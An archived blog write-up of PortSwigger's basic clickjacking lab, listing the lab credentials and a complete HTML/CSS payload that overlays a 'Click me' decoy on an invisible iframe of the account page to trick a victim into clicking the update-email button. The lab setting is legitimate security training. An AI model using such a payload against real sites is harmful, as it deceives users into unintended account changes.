# CLICKJACKING PORTSWIGGER Lab-01

- **Source URL:** https://medium.com/@1101k4rn4/clickjacking-portswigger-lab-01-basic-clickjacking-with-csrf-token-protection-17705fa7f577?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20251126141645/https://medium.com/@1101k4rn4/clickjacking-portswigger-lab-01-basic-clickjacking-with-csrf-token-protection-17705fa7f577
- **Fetched:** 2026-12-11
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/3758 (id 3758)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# CLICKJACKING PORTSWIGGER Lab-01: Basic clickjacking with CSRF token protection

Open and login to the portswigger website and then go to Clickjacking section and open the first lab and click on access lab

click on my account and login to the account using id : ***wiener*** password : *peter*

Now go to exploit server by clicking on it at the top

Now scroll down and go to body section and add the below payload by changing the **src** to your **lab-id**

\<style>

iframe {

position:relative;

width:750px;

height: 600px;

opacity: 1;

z-index: 2;

}

div {

position:absolute;

top:500px;

left:60px;

z-index: 1;

}

\</style>

\<div>Click me\</div>

\<iframe src=”[lab-ID/my-account](https://0a21008c03d0200b80291cfb00a4005b.web-security-academy.net/my-account)">\</iframe>


First store the exploit and click on view exploit to check if everything is working correctly

NOTE there is a glitch in this lab where when the iframe gets loaded on exploit server it is asking to login which you have to login once or else the lab wont get solved which i am facing which some wont so if u are facing the same problem the follow the below steps


Now login using credentials wiener:peter

Now as everything is setup change the opacity of iframe to 0.00001 to make it invisible in background

Now store the payload first and view it and then click deliver exploit to victim if everything is correct then the lab will get solved automatically

NOTE when you followed everything correctly even then if the lab doesnt gets solved then try changing the place of click me text and make it align on the top of update-email button this can be done by changing the value of top and left in the css ctylesheet when it is alligned it should look like the image below
